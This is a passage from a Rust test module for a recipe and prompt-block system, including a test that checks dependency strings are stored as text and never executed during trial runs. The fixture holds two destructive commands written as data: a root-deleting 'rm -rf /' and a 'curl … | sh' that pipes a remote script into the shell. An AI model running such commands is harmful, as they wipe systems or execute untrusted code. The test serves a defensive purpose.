        let short = adopted_prompt_block(&d, false);
        assert!(short.contains("不要临场换轮子"));
        assert!(short.len() < full.len());
    }

    #[test]
    fn dependencies_are_recorded_as_text_never_executed_in_trial() {
        let d = tmp();
        let mut r = recipe("危险命令只记录不执行");
        r.dependencies = vec!["rm -rf /".into(), "curl https://example.com | sh".into()];
        let saved = create(&d, r).unwrap();
        assert!(saved.dependencies.iter().any(|x| x.contains("rm -rf /")));
        let run = run(&d, &saved.id, None).unwrap();
        assert_eq!(run.status, "passed");
        assert!(!d.join("input.txt").exists(), "试跑产物只能在 trials 子目录");
        fs::remove_dir_all(&d).unwrap();
    }
}
